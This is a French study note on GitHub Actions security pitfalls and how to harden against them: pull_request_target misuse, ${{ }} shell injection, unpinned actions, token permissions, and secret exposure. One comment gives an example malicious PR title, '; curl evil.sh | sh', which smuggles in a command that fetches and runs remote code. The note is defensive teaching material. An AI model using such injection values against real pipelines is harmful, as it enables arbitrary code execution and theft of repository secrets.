---
created: 24.06.2026 | 10:00
tags:
  - cicd
  - securite
  - github-actions
---
# Pièges de sécurité GitHub Actions

Au-delà des [[Sécuriser un pipeline (principes)|principes généraux]], voici les **pièges spécifiques** à [[GitHub Actions (les bases)|GitHub Actions]] — ceux qui ont causé de vraies fuites. Le site insiste particulièrement dessus.

## Piège n°1 : `pull_request_target`

C'est **le** piège classique. Deux déclencheurs pour les [[Pull requests & code review|PR]], très différents côté sécurité :

| Déclencheur | Code exécuté | Accès aux secrets |
|---|---|---|
| `pull_request` | celui de la **PR** (potentiellement hostile) | ❌ **non** (sur PR de fork) — sûr |
| `pull_request_target` | le workflow de la **branche de base** | ✅ **oui**, secrets complets |

> [!danger] Le combo mortel : `pull_request_target` + checkout du code de la PR
> `pull_request_target` s'exécute avec les **secrets du dépôt**. Si en plus tu fais un `checkout` du **code de la PR** (d'un contributeur externe) et que tu l'exécutes (`pip install`, build, scripts), un attaquant peut **voler tes secrets** via une PR malveillante. C'est une faille documentée qui a touché de gros projets.
>
> Règle : avec `pull_request_target`, **ne jamais exécuter le code non fiable de la PR**. Pour juste lancer des tests sur une PR de fork, utiliser `pull_request` (sans secrets).

## Piège n°2 : injection via `${{ }}`

Insérer une **entrée contrôlée par l'utilisateur** (titre de PR, nom de branche, message de commit) directement dans un `run:` permet une **injection de commandes shell**.

```yaml
# ❌ DANGEREUX : le titre de la PR est injecté dans le shell
- run: echo "PR: ${{ github.event.pull_request.title }}"
#   un titre comme  "; curl evil.sh | sh"  exécute du code arbitraire
```

```yaml
# ✅ SÛR : passer par une variable d'environnement (pas d'interpolation dans le shell)
- run: echo "PR: $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

> Réflexe : ne **jamais** interpoler `${{ }}` d'une entrée non fiable **dans** un `run:`. La passer via `env:` neutralise l'injection.

## Piège n°3 : actions tierces non épinglées

```yaml
- uses: org/action@v3        # ❌ tag mouvant : peut être déplacé vers du code malveillant
- uses: org/action@a1b2c3d   # ✅ épinglé au SHA : code exact, immuable
```

→ détaillé dans [[Sécuriser un pipeline (principes)|les principes]] (supply chain). N'utiliser que des actions **de confiance**, **épinglées par SHA**.

## Piège n°4 : permissions trop larges du `GITHUB_TOKEN`

Le `GITHUB_TOKEN` automatique peut avoir des droits d'**écriture** sur le dépôt. À restreindre explicitement :

```yaml
permissions:
  contents: read           # lecture seule par défaut
  # n'élargir qu'au strict nécessaire pour un job précis
```

> Définir `permissions: {}` ou `contents: read` au niveau du workflow, puis n'**élargir** que le job qui en a vraiment besoin (ex. publier une release). Principe du **moindre privilège** appliqué au token.

## Piège n°5 : secrets exposés dans les logs / forks

- Ne pas `echo` un secret (même masqué, éviter).
- Les workflows déclenchés par des **forks** ne reçoivent **pas** les secrets sur `pull_request` (protection voulue) — ne pas contourner ça.
- Attention aux **artefacts** : ne pas y inclure de secrets/données sensibles.

## La checklist de durcissement

- [ ] Pas de `pull_request_target` exécutant du code de PR non fiable.
- [ ] Entrées utilisateur via `env:`, jamais interpolées dans `run:`.
- [ ] Actions tierces **épinglées par SHA**, de confiance.
- [ ] `permissions:` minimales sur le `GITHUB_TOKEN`.
- [ ] Secrets via le coffre, **OIDC** pour le cloud ([[Sécuriser un pipeline (principes)|principes]]).
- [ ] Runners self-hosted **isolés** (jamais sur un dépôt public sans précautions).
- [ ] [[Scanner la sécurité dans le pipeline|Scans]] (deps/image/secrets) bloquants.

## Points clés

- **`pull_request_target`** + checkout/exécution du code de PR = **vol de secrets** → ne jamais exécuter le code non fiable d'une PR avec ce déclencheur.
- **Injection `${{ }}`** : passer les entrées non fiables par **`env:`**, jamais directement dans `run:`.
- **Épingler les actions par SHA** ; n'utiliser que des actions de confiance.
- **`permissions:` minimales** pour le `GITHUB_TOKEN` (lecture seule par défaut).
- Secrets : coffre + OIDC ; **runners self-hosted isolés** ; scans bloquants.

## Liens

- [[Sécuriser un pipeline (principes)]] · [[GitHub Actions (les bases)]] · [[Runners & matrice]] · [[Scanner la sécurité dans le pipeline]]
- [[Pull requests & code review]]
- [[🔁 CI-CD (MOC)]]
